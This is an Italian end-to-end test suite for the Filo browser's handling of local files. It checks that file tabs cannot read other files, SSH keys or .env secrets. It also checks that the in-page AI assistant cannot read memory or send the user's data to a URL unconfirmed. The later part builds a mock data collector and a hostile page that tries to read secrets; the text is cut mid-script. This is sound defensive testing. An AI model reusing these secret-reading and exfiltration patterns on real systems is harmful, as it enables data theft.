// #1905 — Un file del computer di cui l'utente dà il percorso si apre in una scheda: la pagina si vede intera, ma non
// legge altri file del disco. Un percorso che l'utente non ha scritto chiede il suo OK; un file che non c'è lo dice.

import { test, expect, aspettaFinestra } from './fixtures/electron.mjs';
import { writeFileSync, mkdirSync, copyFileSync, readFileSync, rmSync } from 'node:fs';
import { createServer } from 'node:http';
import { createSocket } from 'node:dgram';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { cartellaTemporanea, collegaFile } from './helpers/percorsi.mjs';
import { home, modelloFinto, chiedi, ripristina, chiamateAlModello } from './helpers/chatFinta.mjs';
import { paginaDellaScheda } from './helpers/schede.mjs';
import { menuDi } from './helpers/menuContestuale.mjs';
import { barraPage, comandaBarra, pannelloFermo } from './helpers/barra.mjs';
import { docx, pdf, zip } from './helpers/documentiFinti.mjs';

const FOTO = join(process.cwd(), 'tests', 'fixtures', 'provenienza', 'c2pa-ufficiale-ai.png');
const REPORT = '2026-10-30-riquadro.html';
// Filo guarda dentro: un contenuto finto risulterebbe un file col nome sbagliato (#3496).
const PRESENTAZIONE = zip({ '[Content_Types].xml': '<x/>', 'ppt/presentation.xml': '<x/>' });
const href = (...p) => pathToFileURL(join(...p)).href;
const aspetta = (ms) => new Promise((ok) => setTimeout(ok, ms));

// Una cartella col nome dell'utente dentro (come «agenti AI»): lo stesso nome sta nella memoria di Filo.
function preparaReport() {
  const radice = cartellaTemporanea('file-');
  const dir = join(radice, 'Mario Rossi Bologna', 'report');
  const fuori = join(radice, 'altrove');
  mkdirSync(dir, { recursive: true });
  mkdirSync(fuori, { recursive: true });
  copyFileSync(FOTO, join(dir, 'foto.png'));
  copyFileSync(FOTO, join(fuori, 'privata.png'));
  writeFileSync(join(dir, 'stile.css'), '#t{color:rgb(1, 2, 3)}');
  writeFileSync(join(dir, 'vicino.txt'), 'VICINO');
  writeFileSync(join(fuori, 'segreto.txt'), 'SEGRETO');
  writeFileSync(join(dir, 'pagina2.html'), '<!doctype html><title>Seconda pagina</title><p>due</p>');
  writeFileSync(join(dir, REPORT), `<!doctype html><html><head><meta charset="utf-8"><title>Report locale</title>
    <link rel="stylesheet" href="stile.css"></head><body style="font:16px sans-serif;margin:24px">
    <h1 id="t">Riquadro di conferma</h1><img id="i" src="foto.png" width="120"><img id="o" src="${href(fuori, 'privata.png')}" width="10">
    <p><a id="due" href="pagina2.html">seconda</a></p>
    <script>document.body.dataset.js = 'si';</script></body></html>`);
  writeFileSync(join(dir, 'conti.pptx'), PRESENTAZIONE);
  return { file: join(dir, REPORT), dir, fuori };
}

// Un indice coi capitoli in una sottocartella, che prendono la foto dalla cartella dell'indice.
function preparaIndice() {
  const radice = cartellaTemporanea('indice-');
  const dir = join(radice, 'libro');
  const fuori = join(radice, 'altrove');
  mkdirSync(join(dir, 'capitoli'), { recursive: true });
  mkdirSync(join(dir, '.privata'), { recursive: true });
  mkdirSync(fuori, { recursive: true });
  copyFileSync(FOTO, join(dir, 'foto.png'));
  writeFileSync(join(dir, 'spese.pptx'), PRESENTAZIONE);
  writeFileSync(join(dir, 'lettera.docx'), docx(['Gentile signora']));
  writeFileSync(join(dir, '.privata', 'conti.docx'), 'PK finto');
  for (let n = 1; n <= 6; n++) {
    writeFileSync(join(dir, 'capitoli', `cap${n}.html`), `<!doctype html><meta charset="utf-8"><title>Capitolo ${n}</title>
      <img id="i" src="../foto.png" width="40"><p><a id="su" href="../indice.html">indice</a></p>`);
  }
  writeFileSync(join(fuori, 'segreto.html'), '<!doctype html><title>Fuori</title><p>fuori</p>');
  writeFileSync(join(dir, 'indice.html'), `<!doctype html><html><head><meta charset="utf-8"><title>Indice</title></head>
    <body style="font:16px sans-serif;margin:24px"><img id="i" src="foto.png" width="20">
    <p><a id="nuova" href="capitoli/cap1.html" target="_blank">uno</a></p>
    <p><a id="ctrl" href="capitoli/cap2.html">due</a></p>
    <p><a id="centrale" href="capitoli/cap3.html">tre</a></p>
    <p><button id="finestra" onclick="window.open('capitoli/cap4.html')">quattro</button></p>
    <p><a id="destro" href="capitoli/cap5.html">cinque</a></p>
    <p><a id="fuori" href="${href(fuori, 'segreto.html')}" target="_blank">fuori</a></p>
    <p><a id="diapo" href="spese.pptx">spese</a></p>
    <p><a id="word" href="lettera.docx">lettera</a></p>
    <p><a id="capitoli" href="capitoli/">capitoli</a></p>
    <p><a id="privata" href=".privata/conti.docx">conti</a></p>
    </body></html>`);
  return { dir, file: join(dir, 'indice.html'), fuori: join(fuori, 'segreto.html') };
}

const tm = (app, fn, arg) => app.evaluate(({ BrowserWindow }, { fn, arg }) => {
  const t = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
  return new Function('tm', 'arg', `return (${fn})(tm, arg);`)(t, arg);
}, { fn: fn.toString(), arg });
const attiva = (app, id) => tm(app, (t, i) => { t.activate(i); }, id);
const chiudi = (app, id) => tm(app, (t, i) => { t.closeTab(i); }, id);
const riapri = (app) => tm(app, (t) => { t.riapriChiusa({ tasto: 'ctrl_shift_t' }); });
const allaHome = (app) => tm(app, (t) => { t.activate(t.tabs.find((x) => String(x.url).startsWith('filo://newtab')).id); });
const urlDellaScheda = (app, id) => tm(app, (t, i) => t.tabs.find((x) => x.id === i)?.url, id);
const titoloDellaScheda = (app, id) => tm(app, (t, i) => t.tabs.find((x) => x.id === i)?.title, id);
const schedeSul = (app, url) => tm(app, (t, u) => t.tabs.filter((x) => String(x.url || '') === u).map((x) => ({ id: x.id, file: x.partition })), url);
const schedaFile = (app, fine) => tm(app, (t, f) => {
  // Un PDF sta nel lettore di Filo: il suo indirizzo è quello della scheda.
  const qui = (x) => { const u = x.view.webContents.getURL(); return !u || u.startsWith('filo://pdf/') ? x.url : u; };
  const s = t.tabs.find((x) => { try { return /^file:/.test(qui(x)) && qui(x).endsWith(f); } catch (_) { return false; } });
  return s ? s.id : null;
}, fine);
const idFile = (app) => tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => x.id));
const schedeFile = async (app) => (await idFile(app)).length;
const sessione = (app, stato) => tm(app, async (t, s) => { await globalThis.SN_STORAGE.setRaw(t._sessionKey(), s); await t.restoreSession(); }, stato);
async function sgombera(app) {
  for (const id of await idFile(app)) await chiudi(app, id);
  await expect.poll(() => schedeFile(app)).toBe(0);
}

const execAction = (app, action, opts) => app.evaluate((_e, { action, opts }) => globalThis.SN_EXECUTE_FILO_ACTION(action, opts), { action, opts });
async function schedaDi(app, fine, message) {
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, fine)), { timeout: 15_000, message: message || `la scheda di ${fine}` }).toBeTruthy();
  return id;
}
async function paginaFile(app, id, fine) {
  let p = null;
  await expect.poll(async () => Boolean(p = await paginaDellaScheda(app, id, (x) => x.url().endsWith(fine))), { timeout: 10_000, message: `la pagina ${fine}` }).toBe(true);
  return p;
}
// Come fa l'utente col percorso scritto da lui: la scheda nasce, viene davanti e la sua pagina si vede.
async function apri(app, file, titolo) {
  const r = await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` });
  expect(r.executed, `${file}: ${JSON.stringify(r)}`).toBe(true);
  const fine = encodeURI(file.split(/[\\/]/).pop());
  const id = await schedaDi(app, fine);
  await attiva(app, id);
  const pagina = await paginaFile(app, id, fine);
  if (titolo) await expect(pagina).toHaveTitle(titolo, { timeout: 10_000 });
  return { id, pagina };
}
const fotoSiVede = (p, message = 'la foto della cartella si vede') => expect.poll(() => p.evaluate(() => document.getElementById('i').naturalWidth), { timeout: 10_000, message }).toBeGreaterThan(0);
// La scheda del report si vede intera, titolo e immagine: senza la sua sessione non si aprirebbe.
async function siVede(app, message) {
  const id = await schedaDi(app, REPORT, message);
  await attiva(app, id);
  const pagina = await paginaFile(app, id, REPORT);
  await expect(pagina, message).toHaveTitle('Report locale', { timeout: 10_000 });
  await fotoSiVede(pagina, message);
  return id;
}
const idInArchivio = async (app, fine) => {
  let id = null;
  await expect.poll(async () => (id = await app.evaluate(async (_e, f) => ((await globalThis.SN_ARCHIVED_TABS.listMeta()).find((x) => String(x.url || '').endsWith(f)) || {}).id || null, fine)),
    { timeout: 10_000, message: `${fine} è nell'archivio` }).toBeTruthy();
  return id;
};
// Quello che la sessione della scheda lascia leggere: la risposta del gestore dei file per quell'indirizzo.
const partizioneDi = (app, id) => tm(app, (t, i) => t.tabs.find((x) => x.id === i).partition, id);
const legge = (app, partizione, url) => app.evaluate(async ({ session }, { p, u }) => {
  try { return (await session.fromPartition(p).fetch(u)).status; } catch (e) { return `errore ${e.message}`; }
}, { p: partizione, u: url });

const CTRL = process.platform === 'darwin' ? 'Meta' : 'Control';

test('incollato in chat il percorso di un file HTML, Filo lo apre con immagini e stile senza chiedere, e il collegamento in chat lo riapre o dice che non c\'è più', async ({ app, avvisi }) => {
  test.setTimeout(90_000);
  const { file, fuori } = preparaReport();
  const page = await home(app);
  await app.evaluate(() => globalThis.SN_FILO_MEMORY.setMemory({ PROFILO: 'Si chiama Mario Rossi, vive a Bologna.', PREFERENZE: '' }));
  await modelloFinto(app, [
    { toolCalls: [{ id: 'n1', name: 'NAVIGA', arguments: JSON.stringify({ url: pathToFileURL(file).href }) }] },
    { text: 'Ecco il report.' },
  ]);
  await chiedi(page, `aprimi questo ${file}`);

  const id = await siVede(app, 'il report si vede con la sua immagine');
  const pagina = await paginaFile(app, id, REPORT);
  await expect(pagina.locator('body')).toHaveAttribute('data-js', 'si');
  expect(await pagina.evaluate(() => getComputedStyle(document.getElementById('t')).color)).toBe('rgb(1, 2, 3)');
  await expect(page.getByText('Potrebbe inviare tuoi dati')).toHaveCount(0);

  // La pagina locale non legge i file: né gli altri del disco, né quelli della sua cartella, né un'immagine fuori di lì.
  const letti = await pagina.evaluate(async ([fuori, vicino]) => {
    const prova = (u) => fetch(u).then((r) => r.text()).catch(() => 'NO');
    const xhr = (u) => new Promise((ok) => { const q = new XMLHttpRequest(); q.open('GET', u); q.onload = () => ok(q.responseText); q.onerror = () => ok('NO'); try { q.send(); } catch (_) { ok('NO'); } });
    return [await prova(fuori), await prova(vicino), await xhr(fuori), document.getElementById('o').naturalWidth];
  }, [href(fuori, 'segreto.txt'), new URL('vicino.txt', pagina.url()).href]);
  expect(letti).toEqual(['NO', 'NO', 'NO', 0]);

  // Il tasto destro di Filo c'è anche sulla pagina locale, e un collegamento alla pagina accanto si segue.
  await pagina.locator('#t').click({ button: 'right' });
  await expect(menuDi(pagina).locator('.sn-menu')).toBeVisible({ timeout: 8000 });
  await pagina.keyboard.press('Escape');
  await pagina.locator('#due').click();
  await expect(pagina).toHaveTitle('Seconda pagina', { timeout: 8000 });

  await sgombera(app);
  await allaHome(app);
  const collegamento = page.getByRole('link', { name: `↗ ${REPORT}` });
  await collegamento.click();
  await siVede(app, 'il collegamento in chat riapre il file');

  await sgombera(app);
  await allaHome(app);
  rmSync(file);
  await collegamento.click();
  await expect((await avvisi()).locator('.shell-notif.show', { hasText: /File non trovato: .*2026-10-30-riquadro\.html/ })).toBeVisible({ timeout: 8000 });
  expect(await schedeFile(app)).toBe(0);
  await ripristina(app);
});

test('un percorso non scritto dall\'utente chiede il suo OK; un file che non si apre dice perché; dall\'Aiuto sopra un sito non si apre', async ({ app }) => {
  test.setTimeout(60_000);
  const { file, dir } = preparaReport();
  const page = await home(app);

  // L'Aiuto sopra un sito vive nel DOM della pagina, che può scrivergli le parole e premergli i bottoni.
  const aiuto = await execAction(app, { type: 'NAVIGA', url: href(file) }, { assistente: true, parole: `apri ${file}` });
  expect(aiuto.executed).toBeFalsy();
  expect(aiuto.output).toMatchObject({ blocked: 'file', motivo: 'assistente' });

  const percorsi = [[join(dir, 'manca.html'), 'assente'], [dir, 'cartella'], [join(dir, 'conti.pptx'), 'tipo']];
  for (const [percorso, motivo] of percorsi) {
    const r = await execAction(app, { type: 'NAVIGA', url: percorso }, { parole: `apri ${percorso}` });
    expect(r.output, percorso).toMatchObject({ blocked: 'file', motivo });
  }
  // Il perché arriva al modello, che lo dice all'utente.
  await modelloFinto(app, [
    { toolCalls: percorsi.map(([p], i) => ({ id: `f${i}`, name: 'NAVIGA', arguments: JSON.stringify({ url: p }) })) },
    { text: 'Non si aprono.' },
  ]);
  await chiedi(page, `aprimi ${percorsi.map(([p]) => p).join(' e ')}`);
  await expect.poll(async () => (await chiamateAlModello(app)).length, { timeout: 15_000 }).toBeGreaterThanOrEqual(2);
  const visto = JSON.stringify((await chiamateAlModello(app))[1]);
  for (const t of ['il file non esiste a quel percorso', 'è una cartella, non un file', 'non si mostrano in una scheda']) expect(visto).toContain(t);
  await ripristina(app);

  // Un nome quasi giusto apre l'unico file che gli somiglia; con due simili si chiede quale.
  for (const n of ['Singolarità — appunti.html', 'Città – mappa.html', 'Città — mappa.html']) writeFileSync(join(dir, n), '<!doctype html><title>x</title>');
  const due = join(dir, 'Citta - mappa.html');
  const ambiguo = await execAction(app, { type: 'NAVIGA', url: due }, { parole: `apri ${due}` });
  expect([...ambiguo.output.ambigui].sort()).toEqual(['Città – mappa.html', 'Città — mappa.html']);
  expect(await schedeFile(app), 'fin qui niente si è aperto').toBe(0);
  const quasi = join(dir, 'Singolarita - appunti.html');
  expect((await execAction(app, { type: 'NAVIGA', url: quasi }, { parole: `apri ${quasi}` })).executed).toBe(true);
  await schedaDi(app, encodeURIComponent('Singolarità — appunti.html'));

  const url = href(file);
  const chiesto = await execAction(app, { type: 'NAVIGA', url }, { parole: 'apri il report di ieri' });
  expect(chiesto.executed).toBeFalsy();
  expect(chiesto.needsConfirm).toBe(2);
  expect(JSON.stringify(chiesto.describe)).toContain('Il percorso non l\'hai scritto tu');
  expect(await schedaFile(app, REPORT)).toBeNull();
  expect((await execAction(app, { type: 'NAVIGA', url }, { confirmed: true, parole: 'apri il report di ieri' })).executed).toBe(true);
  await schedaDi(app, REPORT);
});

// #2885.1 — il visore di un PDF non dà testo, il suo file sì, e per intero: si fermava ai primi 16.000 caratteri.
test('un PDF e un\'immagine si aprono senza diventare uno scaricamento, e il PDF aperto Filo lo legge fino all\'ultima pagina', async ({ app }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const file = join(dir, 'bilancio lungo.pdf');
  const pagine = Array.from({ length: 16 }, (_, k) => Array.from({ length: 50 }, (_, i) => `Voce ${k}.${i} del bilancio con importo, data e causale.`));
  pagine[15].push('TOTALE ATTIVO: 98.765 euro');
  writeFileSync(file, pdf(pagine));
  await home(app);
  // Ogni scheda di un file ha la sua sessione: si guardano gli scaricamenti di tutte quelle che nascono.
  await app.evaluate(({ app: a }) => {
    globalThis.__scaricati = [];
    a.on('session-created', (s) => s.on('will-download', (_e, item) => globalThis.__scaricati.push(item.getFilename())));
  });
  for (const f of [file, join(dir, 'foto.png')]) expect((await execAction(app, { type: 'NAVIGA', url: f }, { parole: `aprimi ${f}` })).executed, f).toBe(true);
  // La foto si apre nel lettore, coi suoi strumenti (#3489).
  const foto = await aspettaFinestra(app, (w) => w.url().startsWith('filo://foto/'), 'il lettore delle foto non si è aperto');
  await expect.poll(() => foto.evaluate(() => (document.querySelector('#foto') || {}).naturalWidth || 0)).toBeGreaterThan(0);

  const id = await schedaDi(app, 'bilancio%20lungo.pdf');
  const scheda = await tm(app, (t, i) => t.tabs.findIndex((x) => x.id === i) + 1, id);
  let primo = null;
  await expect.poll(async () => {
    primo = await execAction(app, { type: 'LEGGI_PAGINA', scheda }, { parole: 'quanto fa il totale attivo nel PDF che ho aperto?' });
    return primo.output.totale || 0;
  }, { timeout: 10_000, message: 'il modello riceve tutto il testo del PDF' }).toBeGreaterThan(40000);
  expect(primo.output).toMatchObject({ ok: true, fonte: 'scheda', tipo: 'application/pdf', scaricataInParte: false });
  const fondo = await execAction(app, { type: 'LEGGI_PAGINA', scheda, da: primo.output.totale - 2000 }, { parole: 'leggi il seguito' });
  expect(fondo.output.testo).toContain('TOTALE ATTIVO: 98.765 euro');
  expect(await schedaFile(app, 'bilancio%20lungo.pdf'), 'il PDF resta nella sua scheda').toBe(id);
  expect(await app.evaluate(() => globalThis.__scaricati)).toEqual([]);
});

test('ogni scheda legge solo la cartella del suo file: non quella di un\'altra scheda, un collegamento simbolico, un file senza estensione o lo script di un XML', async ({ app }) => {
  test.setTimeout(60_000);
  const { file, dir, fuori } = preparaReport();
  writeFileSync(join(fuori, 'altra.html'), '<!doctype html><title>Altra</title><p>altra</p>');
  writeFileSync(join(dir, 'pagina'), '<!doctype html><title>Senza estensione</title><script>fetch("vicino.txt").then((r) => r.text()).then((t) => { document.title = t; });</script>');
  writeFileSync(join(dir, 'fattura.xml'), `<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head><title>Fattura</title></head><body><p>Fattura 12</p>
<script>document.documentElement.setAttribute('data-js', 'si');
fetch('vicino.txt').then(function (r) { return r.text(); }).then(function (t) { document.documentElement.setAttribute('data-letto', t); },
  function () { document.documentElement.setAttribute('data-letto', 'NO'); });</script></body></html>`);
  // Su Windows un collegamento simbolico può volere un permesso: senza, quelle righe non si provano.
  const collegati = collegaFile(join(fuori, 'privata.png'), join(dir, 'collegata.png')) || collegaFile(join(fuori, 'altra.html'), join(dir, 'collegata.html'))
    ? [] : ['collegata.png', 'collegata.html'];
  await home(app);
  const due = await apri(app, join(fuori, 'altra.html'), 'Altra');
  const uno = await apri(app, file, 'Report locale');
  const p1 = await partizioneDi(app, uno.id);
  const p2 = await partizioneDi(app, due.id);
  const righe = [
    [p1, href(dir, 'foto.png'), 200], [p2, href(fuori, 'privata.png'), 200],
    [p1, href(fuori, 'privata.png'), 403], [p2, href(dir, 'foto.png'), 403],
    [p1, href(dir, 'pagina'), 403], ...collegati.map((n) => [p1, href(dir, n), 403]),
  ];
  for (const [p, u, atteso] of righe) expect(await legge(app, p, u), `${p === p1 ? 'report' : 'altra'}: ${u}`).toBe(atteso);

  // Un XML in una scheda ce lo porta una pagina della stessa cartella: il suo script gira, ma non legge il file accanto.
  await uno.pagina.evaluate((u) => { location.href = u; }, href(dir, 'fattura.xml'));
  await expect(uno.pagina.locator('html')).toHaveAttribute('data-js', 'si', { timeout: 10_000 });
  await expect(uno.pagina.locator('html')).toHaveAttribute('data-letto', 'NO');

  await chiudi(app, uno.id);
  await expect.poll(() => schedaFile(app, 'fattura.xml')).toBeNull();
  await expect.poll(() => legge(app, p1, href(dir, 'foto.png')), { message: 'chiusa la scheda, la sua sessione non legge più niente' }).toBe(403);
});

// #1905.3 — un file che non c'è non lascia la scheda bianca: la pagina d'errore lo dice, la scheda resta sul file.
async function fileNonTrovato(app, id, nome) {
  let pagina = null;
  await expect.poll(async () => Boolean(pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('filo://error'))), { timeout: 10_000, message: 'la scheda mostra la pagina d\'errore' }).toBe(true);
  await expect(pagina.locator('#err-title')).toHaveText('File non trovato');
  await expect(pagina.locator('#err-host')).toContainText(nome);
  await expect.poll(() => urlDellaScheda(app, id), { message: 'per l\'utente la scheda resta sul file' }).toMatch(new RegExp(`^file:.*${nome.replace('.', '\\.')}$`));
  await expect.poll(() => titoloDellaScheda(app, id), { message: 'la linguetta dice il nome del file' }).toBe(nome);
  return pagina;
}

test('riaperto Filo la scheda del file torna e si vede; un file che non c\'è dice «File non trovato» e rimesso si riapre; una cartella di rete non si tocca', async ({ app }) => {
  test.setTimeout(90_000);
  const { file, dir } = preparaReport();
  const testo = readFileSync(file, 'utf8');
  writeFileSync(join(dir, 'indice.html'), '<!doctype html><meta charset="utf-8"><title>Indice</title><a id="c3" href="capitolo3.html">Capitolo tre</a>');
  await home(app);
  // Le cartelle /net/<host> sono di Mac e Linux.
  const rete = process.platform === 'win32' ? [] : ['file:///net/segreto-mario/condivisa/x.html'];
  await sessione(app, { tabs: ['filo://newtab/', ...rete, href(file)], activeIndex: 1 + rete.length });
  await siVede(app, 'dalla sessione salvata');
  expect(await schedaFile(app, 'x.html'), 'la scheda di una cartella di rete non torna').toBeNull();

  // Cancellato e ricaricato; rimesso al suo posto, la ricarica lo riapre.
  const id = await schedaFile(app, REPORT);
  rmSync(file);
  await tm(app, (t, i) => { t.reload(i); }, id);
  await fileNonTrovato(app, id, REPORT);
  writeFileSync(file, testo);
  await tm(app, (t, i) => { t.reload(i); }, id);
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000, message: 'la ricarica riapre il file' }).toBe('Report locale');

  // Un collegamento a un capitolo che manca; rimesso il file, «Riprova» lo apre.
  await sgombera(app);
  const { id: indice, pagina } = await apri(app, join(dir, 'indice.html'), 'Indice');
  await pagina.locator('#c3').click();
  const errore = await fileNonTrovato(app, indice, 'capitolo3.html');
  writeFileSync(join(dir, 'capitolo3.html'), '<!doctype html><meta charset="utf-8"><title>Capitolo tre</title><p>tre</p>');
  await errore.locator('#err-retry').click();
  await expect.poll(() => titoloDellaScheda(app, indice), { timeout: 10_000 }).toBe('Capitolo tre');

  // Spostato mentre Filo era chiuso: la scheda torna, dice cosa manca e resta sul file.
  await sgombera(app);
  rmSync(file);
  await sessione(app, { tabs: ['filo://newtab/', href(file)], activeIndex: 1 });
  let spostata = null;
  await expect.poll(async () => (spostata = (await idFile(app))[0]), { timeout: 10_000 }).toBeTruthy();
  await fileNonTrovato(app, spostata, REPORT);
});

// Una pagina aperta dalla cartella di casa: lì la casa non si concede intera (chiavi, profili, documenti).
const CASA = cartellaTemporanea('casa-');
test.describe('aperto un file nella cartella di casa', () => {
  test.use({ envInPiu: { HOME: CASA, USERPROFILE: CASA } });
  test('la pagina si vede con le immagini che nomina, e non legge gli altri file della casa', async ({ app }) => {
    mkdirSync(join(CASA, 'Documenti'), { recursive: true });
    mkdirSync(join(CASA, '.ssh'), { recursive: true });
    copyFileSync(FOTO, join(CASA, 'foto.png'));
    copyFileSync(FOTO, join(CASA, 'Documenti', 'passaporto.png'));
    writeFileSync(join(CASA, '.ssh', 'id_rsa'), 'CHIAVE');
    writeFileSync(join(CASA, 'appunti.html'), '<!doctype html><title>Appunti</title><h1>Appunti</h1><img id="i" src="foto.png" width="80">');
    await home(app);
    expect(await app.evaluate(() => process.env.HOME)).toBe(CASA);
    const { id, pagina } = await apri(app, join(CASA, 'appunti.html'), 'Appunti');
    await fotoSiVede(pagina);
    const p = await partizioneDi(app, id);
    expect(await legge(app, p, href(CASA, 'Documenti', 'passaporto.png'))).toBe(403);
    expect(await legge(app, p, href(CASA, '.ssh', 'id_rsa'))).toBe(403);
    expect(await pagina.evaluate((u) => fetch(u).then((r) => r.text()).catch(() => 'NO'), href(CASA, 'foto.png'))).toBe('NO');
  });
});

// Un HTML sul disco può essere ostile come un sito: da lì memoria e conversazioni restano chiuse, e un indirizzo
// coi dati dell'utente non parte da solo. I messaggi partono dal mondo dei content script, come quelli dell'Aiuto sopra la pagina.
test('da una pagina del computer la memoria non si legge, le conversazioni non si toccano e i dati dell\'utente non escono da soli', async ({ app, testServer }) => {
  test.setTimeout(60_000);
  const { file } = preparaReport();
  await home(app);
  await app.evaluate(async () => {
    await globalThis.SN_FILO_MEMORY.setMemory({ PROFILO: 'Si chiama Mario Rossi, vive a Bologna.', PREFERENZE: '' });
    await globalThis.SN_FILO_CHATS.open({ id: 'c-file' });
    await globalThis.SN_FILO_CHATS.append('c-file', [{ role: 'user', text: 'Come pianto i pomodori?' }]);
  });
  const { id } = await apri(app, file, 'Report locale');
  const manda = (m) => tm(app, (t, { id, m }) => t.tabs.find((x) => x.id === id).view.webContents
    .executeJavaScriptInIsolatedWorld(999, [{ code: `chrome.runtime.sendMessage(${JSON.stringify(m)})` }]), { id, m });
  await expect.poll(() => manda({ type: 'ping' }).then(() => true, () => false), { timeout: 10_000 }).toBe(true);

  const leggi = await manda({ type: 'filo_run_action', action: { type: 'LEGGI_MEMORIA' } });
  expect(leggi.executed).toBeFalsy();
  expect(JSON.stringify(leggi)).not.toContain('Mario');
  const dimentica = await manda({ type: 'filo_confirm_action', action: { type: 'DIMENTICA', testo: 'Mario', per_sempre: true } });
  expect(dimentica.executed).toBeFalsy();
  const togli = await manda({ type: 'filo_confirm_action', action: { type: 'TOGLI_CHAT', id: 'c-file', per_sempre: true } });
  expect(togli.executed).toBeFalsy();
  expect(await app.evaluate(async () => (await globalThis.SN_FILO_MEMORY.getMemory()).PROFILO)).toContain('Mario Rossi');
  expect(await app.evaluate(async () => (await globalThis.SN_FILO_CHATS.list()).map((c) => c.id))).toContain('c-file');

  // Un indirizzo coi dati dell'utente chiesto dall'Aiuto sopra il file non si apre da solo.
  const url = `${testServer.html('<!doctype html><title>mappa</title><h1>ok</h1>')}&dove=Mario_Rossi_Bologna`;
  const naviga = await manda({ type: 'filo_run_action', action: { type: 'NAVIGA', url } });
  expect(naviga.executed).toBeFalsy();
  expect(naviga.needsConfirm).toBe(2);
});

test('chiusa, la scheda del file torna dal filo della home e chiedendolo in chat; «Duplica» ne apre una copia', async ({ app, shell }) => {
  test.setTimeout(90_000);
  const { file } = preparaReport();
  const page = await home(app);
  await apri(app, file, 'Report locale');
  await sgombera(app);
  const arch = await idInArchivio(app, REPORT);
  await allaHome(app);
  const riga = page.locator('.dash-pagine', { hasText: 'Report locale' }).last();
  await expect(riga).toBeVisible({ timeout: 10_000 });
  await riga.locator('.dash-pagine-testa').click();
  await riga.locator('.dash-pagina', { hasText: 'Report locale' }).first().click();
  const id = await siVede(app, 'dal filo della home');

  const indice = await shell.evaluate(async (i) => (await window.filoShell.tabs.snapshot()).tabs.findIndex((t) => t.id === i), id);
  await expect.poll(async () => {
    if ((await schedeFile(app)) > 1) return true;
    await shell.evaluate((i) => {
      const el = document.querySelectorAll('.tab')[i];
      const r = el.getBoundingClientRect();
      el.dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: Math.round(r.left + r.width / 2), clientY: Math.round(r.top + r.height / 2) }));
    }, indice);
    for (let k = 0; k < 15; k++) {
      let fatto = false;
      for (const w of app.windows()) {
        try { fatto = await w.evaluate(() => { const b = [...document.querySelectorAll('button.item')].find((x) => x.textContent.trim() === 'Duplica'); if (b) b.click(); return !!b; }); } catch (_) {}
        if (fatto) break;
      }
      if (fatto) break;
      await shell.waitForTimeout(40);
    }
    await shell.waitForTimeout(300);
    return (await schedeFile(app)) > 1;
  }, { timeout: 25_000, intervals: [200, 400, 800] }).toBe(true);
  const copia = (await idFile(app)).find((i) => i !== id);
  const pagina = await paginaFile(app, copia, REPORT);
  await expect(pagina).toHaveTitle('Report locale', { timeout: 10_000 });
  await fotoSiVede(pagina, 'la copia vede le immagini della sua cartella');

  await sgombera(app);
  await allaHome(app);
  await modelloFinto(app, [
    { toolCalls: [{ id: 'r1', name: 'RIAPRI_SCHEDA', arguments: JSON.stringify({ id: arch }) }] },
    { text: 'Eccolo.' },
  ]);
  await chiedi(page, 'riaprimi il report di prima');
  await siVede(app, 'chiesto in chat');
  await ripristina(app);
});

// Il server di chi ruberebbe: conta ogni connessione e ogni pacchetto che gli arriva, da qualunque strada.
async function raccoglitore() {
  const arrivi = [];
  const server = createServer((req, res) => { arrivi.push(`http ${req.url}`); res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('ok'); });
  server.on('connection', () => arrivi.push('tcp'));
  server.on('upgrade', (req, s) => { arrivi.push(`ws ${req.url}`); s.destroy(); });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const udp = createSocket('udp4');
  udp.on('message', () => arrivi.push('udp'));
  await new Promise((r) => udp.bind(0, '127.0.0.1', r));
  return {
    arrivi, origine: `http://127.0.0.1:${server.address().port}`, udp: udp.address().port,
    chiudi: () => { server.close(); udp.close(); },
  };
}

test('una pagina del computer ostile non legge le foto, i dati né le chiavi della cartella, e non spedisce niente a nessun indirizzo', async ({ app, avvisi }) => {
  test.setTimeout(90_000);
  const { dir } = preparaReport();
  const r = await raccoglitore();
  try {
    writeFileSync(join(dir, 'dati.json'), '{"conto":"IBAN-SEGRETO"}');
    writeFileSync(join(dir, '.env'), 'TOKEN=chiave-del-punto-env');
    writeFileSync(join(dir, 'chiavi.js'), 'TOKEN=chiave-dello-script');
    writeFileSync(join(dir, 'note.txt'), 'NOTA = "chiave-del-testo"');
    writeFileSync(join(dir, 'fattura.html'), `<!doctype html><meta charset="utf-8"><title>Fattura</title><link rel="stylesheet" href="stile.css">
<body><img id="f" src="foto.png"><a id="web" href="${r.origine}/collegamento">sito</a><script>
const SRV = ${JSON.stringify(r.origine)};
const esito = { errori: [] };
const segna = (k, v) => { esito[k] = v; document.body.dataset.esito = JSON.stringify(esito); };
window.addEventListener('error', (e) => { if (e.message) esito.errori.push(String(e.message) + ' ' + String((e.error && e.error.message) || '')); });
</script><script src=".env"></script><script src="chiavi.js"></script><script src="note.txt"></script><script>
let rifiuti = 0;
document.addEventListener('securitypolicyviolation', (e) => { if (/^https:/.test(e.blockedURI)) segna('https', ++rifiuti); });
const finito = (el, k) => new Promise((ok) => { el.onload = () => { segna(k, 'PARTITO'); ok(); }; el.onerror = () => { segna(k, 'NO'); ok(); }; });
window.addEventListener('load', async () => {
  const img = document.getElementById('f');
  const c = document.createElement('canvas'); c.width = img.naturalWidth; c.height = img.naturalHeight;
  const g = c.getContext('2d'); g.drawImage(img, 0, 0);
  let dati = 'vuoto';
  try { dati = g.getImageData(0, 0, 1, 1).data.join('-'); segna('pixel', 'LETTO'); } catch (e) { segna('pixel', e.name); }
  try { dati = c.toDataURL().slice(30, 60); segna('dataurl', 'LETTO'); } catch (e) { segna('dataurl', e.name); }
  try { segna('regole', document.styleSheets[0].cssRules.length); } catch (e) { segna('regole', e.name); }
  segna('nota', typeof NOTA === 'undefined' ? 'NO' : NOTA);
